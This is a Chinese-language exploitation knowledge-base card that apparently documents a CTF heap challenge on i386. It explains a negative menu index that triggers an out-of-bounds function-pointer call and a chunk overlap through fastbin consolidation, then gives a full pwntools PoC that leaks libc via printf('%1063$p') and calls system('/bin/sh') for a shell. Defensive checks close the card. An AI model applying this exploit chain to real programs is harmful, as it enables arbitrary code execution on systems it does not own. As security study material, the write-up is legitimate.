---
id: binary-pwn-heap-funcptr-prefix-chunk-negative-menu-index-printf-leak-system
title: 堆块头部内嵌 {show,destroy} 函数指针表 + 菜单 getchar-'a' 无下界：输入 '^' 让菜单返回负数下标，越界调用上一块 data 末尾 4 字节作函数指针；堆合并重叠后把该槽依次填 printf（%1063$p 泄 libc）和 system + /bin/sh
type: scenario
domain: binary
path: binary/pwn/heap
technique: chunk-funcptr-prefix-negative-menu-index-overlap-printf-system
tags:
- pwn
- heap
- i386
- negative-index
- function-pointer
- menu
- heap-overlap
- format-string
- libc-leak
- system
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1382
  verified_at: '2026-12-18T22:42:31+08:00'
  notes: 已对照原文与截图核对：chunk 头部 show/destroy 函数指针、menu getchar()-"a" 负下标(^)读 v3-12 处指针、0x60 块 v3-12 落在上一块 data 末尾、free 后 0xe0 合并重叠、%1063$p 泄 libc(图13/14 验证 1063)、system(/bin/sh)；PoC 为等价整理，未复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-funcptr-prefix-chunk-negative-menu-index-printf-leak-system/
draft: false
kb_aliases:
- 堆块头部函数指针表 负下标菜单 越界调用
- getchar - 'a' 负数菜单下标
- 上一块 data 末尾当函数指针
- 堆合并重叠 printf 格式化串泄 libc
- heap funcptr prefix negative menu index printf system
---

## 一句话结论

一个 i386 笔记程序 `new(size)` 把 `malloc(size + 16)` 的块头当成「对象」：偏移 0 是 `show` 函数指针、偏移 4 是 `destroy` 函数指针、偏移 8 是 flags、偏移 12 是长度 n，偏移 16 起才是 data；`open` 里的菜单 `menu()` 用 `getchar() - 'a'` 算选项下标，`if (v3 < i)` 只做上界判断、没有下界检查——输入 `'^'`（0x5E < 0x61）使返回值成负数（-2），随后 `(*(v3 + 4*(v0-1)))(v3)` 就读到 `v3 - 12` 处的 dword 当函数指针调用。对 0x60 的块，`v3 - 12` 正好是上一块 `data` 的最后一格，于是「在上一块 data 末尾写 4 字节函数地址」即可借 `(函数)(当前块指针)` 调用任意单参函数：先 `free` 掉相邻两块、再 `new(0xe0-16)` 让释放块合并重叠，把上一块末尾写成 `printf@plt`、把当前块指针处摆上 `"%1063$p"` 泄 `__libc_start_main+247` 算 libc；再重叠回来把槽换成 `system`、当前块指针处换成 `"/bin/sh"` → `system("/bin/sh")`。

## 原理

- **块内「对象」布局**：`new()` 做 `v = malloc(n + 16)`，随后写 `v[0] = show_fn; v[1] = destroy_fn; v[2] = 1; v[3] = n;`，再 `fgets(v + 16, n, stdin)` 读 data。对象头就是 4 个 dword 的函数指针/标志/长度。
- **open 的调用约定**：打开一个块时可选择编辑：`fgets(&s, 0x1000, stdin); strncpy(v + 16, &s, *(v + 12));`（长度取块内 n 字段）；然后 `v0 = menu(&v4)`，最后 `(*(v3 + 4 * (v0 - 1)))(v3)`——即按菜单返回值取块头的「函数指针」调用，参数是块指针 `v3` 本身。
- **菜单负下标**：`menu()` 里 `v3 = getchar() - 'a'`；`if (v3 < i) result = v3 + 1; else result = 0;`——没有 `v3 >= 0` 检查。输入 `'^'`（94）时 `v3 = -3 < 2` → `result = -2` → `v0 - 1 = -3`，`v3 + 4*(-3) = v3 - 12`。
- **-12 落在上一块 data 末尾**：块大小 `malloc(0x60+16=0x70)` 加头部后 glibc chunk 间隔 0x78（i386）。当前块 user 指针 `v3 = prev_user + 0x78`，`v3 - 12 = prev_user + 0x6c = prev_data + 0x5c`（data 从 user+16 起）——正是上一块 0x60 字节 data 的最后 4 字节。所以 `open_edit(0, "a"*0x5c + p32(addr))` 后 `open_edit(1, ..., '^')` 就是 `(*(addr))(chunk1_ptr)`，可调用任意地址的单参函数（原 exp 先用 `free` / `printf@plt`）。
- **堆合并制造重叠**：依次 `free(chunk1)`（刚被 `'^'` 调 `free`）与 `delete(0)` 后，两块 0x78 的 fastbin 块在下一次大一点的 `malloc(0xe0)` 触发 `malloc_consolidate` 时合并，返回给 0xe0 请求的块从 chunk0 起、横跨原 chunk1；旧 chunk1 指针仍留在槽位数组里，于是后续往「新块」里写 data 能同时控制 (a) 旧 chunk1 指针处的字符串内容（`%1063$p` 或 `/bin/sh`）和 (b) 旧 chunk1 指针 −12 处（新块 data 偏移 0x5c）的函数指针。
- **泄 libc**：把函数槽填 `printf@plt`、让旧 chunk1 指针指向 `"%1063$p"`，触发 `'^'` → `printf("%1063$p")`；`%1063$p` 是 gdb 调试出来的栈位置（从格式化串参数槽 0xff952cb0 到 main 返回地址 0xff953d4c 的偏移按 4 字节折算 1063/1067），打出 `__libc_start_main+247` → `libc_base = leak − 0x18637`。
- **system('/bin/sh')**：`delete(0)` 把 0xe0 块再次 free；再 `new(0xe0-16, payload2)` 拿回同址，payload2 把函数槽换 `system`、旧 chunk1 指针处换 `"/bin/sh\0"`；再 `'^'` → `system("/bin/sh")`。
- **one_gadget**：原 exp 试过 one_gadget 不行，只能老老实实构造 `system("/bin/sh")`。

## 触发条件

- 块内对象头部含函数指针、且某个函数 `(*(base + 4*(k)))(base)` 的下标 k 来自 `getchar() - 'a'` 之类的字符减法，只有上界判断没有 `>= 0` 检查。
- 块大小使 `ptr - 12` 恰好落在上一块可控 data 的范围内（本例 0x60 数据块间隔 0x78 → 偏移 0x5c）。
- 可以编辑上一块 data（`open`+edit，长度取块内 n 字段，正常范围内可写满）、且可 free 相邻块并再申请更大的块使 fastbin 合并重叠。
- libc 版本可确定（`__libc_start_main_ret` 偏移如 0x18637）；`printf` 的 `%N$p` 能打到已知栈位置（要 gdb 量），或者有别的泄法。
- NX 开启也能打（不写 shellcode）；Canary 不影响（不走栈溢出）。

## 利用步骤

1. 新建三块 size=0x60 的块（chunk0/1/2），此时 data 可写 0x60 字节。
2. 编辑 chunk0：`"a"*0x5c + p32(free)`（把 chunk0 data 最后一格填 free 的地址）——使 chunk1 的 `v3-12` 指向它。
3. `open_edit(1, "bbbb", '^')` → 调用 `free(chunk1_ptr)`（chunk1 的 `'^'` 触发 `(*(chunk1-12))(chunk1)`）；再 `delete(0)` 释放 chunk0。
4. `new(0xe0 - 16, payload1)`：`payload1 = "a"*0x5c + p32(printf@plt) + "a"*8 + "%1063$p\x00"`。大块触发 fastbin consolidate，新块从 chunk0 起、覆盖旧 chunk1；data 偏移 0x5c 是 printf 槽、偏移 0x68（旧 chunk1 指针处）是 `%1063$p`。
5. `open_not_edit(1, '^')` → `printf("%1063$p")` → leak `__libc_start_main+247`；`libc_base = leak − 0x18637`。
6. `delete(0)` 再 free 该 0xe0 块；`new(0xe0 - 16, payload2)`，`payload2 = "a"*0x5c + p32(system) + "a"*8 + "/bin/sh\x00"`。
7. `open_not_edit(1, '^')` → `system("/bin/sh")` → shell。

## PoC

```python
from pwn import *
p = process('./chall')                # 原题远程地址略
libc = ELF('./libc-2.23.so.i386')

def new(size, content):
    p.sendlineafter(b"::> ", b"a"); p.sendlineafter(b"size > ", str(size).encode())
    p.sendlineafter(b"data > ", content)
def open_edit(idx, content, choose=b'a'):
    p.sendlineafter(b"::> ", b"b"); p.sendlineafter(b"id > ", str(idx).encode())
    p.sendlineafter(b"edit (Y/n)", b"y"); p.sendlineafter(b"content > ", content)
    p.sendlineafter(b"::> ", choose)
def open_not_edit(idx, choose=b'a'):
    p.sendlineafter(b"::> ", b"b"); p.sendlineafter(b"id > ", str(idx).encode())
    p.sendline(b"n"); p.sendlineafter(b"::> ", choose)
def delete(idx):
    p.sendlineafter(b"::> ", b"c"); p.recvline(); p.sendline(str(idx).encode())

new(0x60, b"aaaa")                    # chunk0
new(0x60, b"bbbb")                    # chunk1
new(0x60, b"cccc")                    # chunk2

open_edit(0, b"a"*0x5c + p32(elf.symbols['free']))   # chunk0 data 末尾指向 free
open_edit(1, b"bbbb", b'^')                          # 'a'-3 => 负下标 => 调 [chunk0 data 末尾](chunk1)
delete(0)

payload1 = b"a"*0x5c + p32(elf.plt['printf']) + b"a"*8 + b"%1063$p\x00"
new(0xe0 - 16, payload1)              # 合并后的大块覆盖旧 chunk1

open_not_edit(1, b'^')                # printf("%1063$p")
leak = int(p.recv(10), 16)
libc_base = leak - 0x18637            # __libc_start_main_ret 偏移
system = libc_base + libc.symbols['system']

delete(0)
payload2 = b"a"*0x5c + p32(system) + b"a"*8 + b"/bin/sh\x00"
new(0xe0 - 16, payload2)
open_not_edit(1, b'^')                # system("/bin/sh")
p.interactive()
```

说明：`0x5c`、`0x68`（旧 chunk1 指针在 data 内的偏移）、`%1063$p` 与 `0x18637` 都是原题二进制/libc 实测值；换环境需要 gdb 重测（例如在 printf 前下断看格式化参数槽与 main 返回地址的栈偏移）。`'^'` 换成任何 `< 'a'` 的字符都可以（如 0x60）。原 exp 里 `open_not_edit` 的 `choose='^'` 即菜单处输入 0x5E。

## 变体与关联

- **负下标菜单/数组**：[[binary-pwn-heap-menu-negative-index-show-leak]]（show 负索引泄内存）、[[binary-pwn-stack-negative-index-fgets-return-address-jmp-rax-shellcode]]、[[binary-pwn-stack-numeric-input-array-oob-loop-counter-stack-shellcode]]。
- **块头函数指针型堆题**：[[binary-pwn-heap-alloc-0x1c-edit-limit-0x28-chunk-funcptr-backdoor]]、[[binary-pwn-heap-uaf-function-pointer-hijack]]、[[binary-pwn-heap-pack-stale-cap-oob-note-struct-function-pointer]]。
- **格式化串泄 libc**：常规 `%N$p` 泄栈上返回地址算 libc 基数（如 [[binary-pwn-format-string-canary-libc-leak-rop-system]]）；本卡是把 `printf` 当「被越界调用的函数」用。
- **变体**：若 `v3 - 12` 不是可控 data 末尾，可尝试其它负字符（如 0x60→不同负偏移）命中其他函数指针；若无法合并重叠，可改用 UAF 后重新分配同尺寸块写入。

## 检测与防御

- **代码**：菜单下标必须做 `if (c < 'a' || c >= 'a' + 数量)` 双边界检查；不要用 `getchar() - 'a'` 直接当数组下标，更不要用「用户可控下标」直接索引函数指针表。
- **内存布局**：函数指针表不要与可写 data 放在同一对象；对象头长度/标志应校验（`n` 不该被用户 edit 覆盖）。
- **审计/检测**：搜 `(*(base + 4*(x)))(base)`、菜单里的减法下标、`malloc(size+16)` 后头 16 字节放函数指针的代码；运行期看越界函数指针调用（如 free@plt/printf@plt 被当回调）可告警。
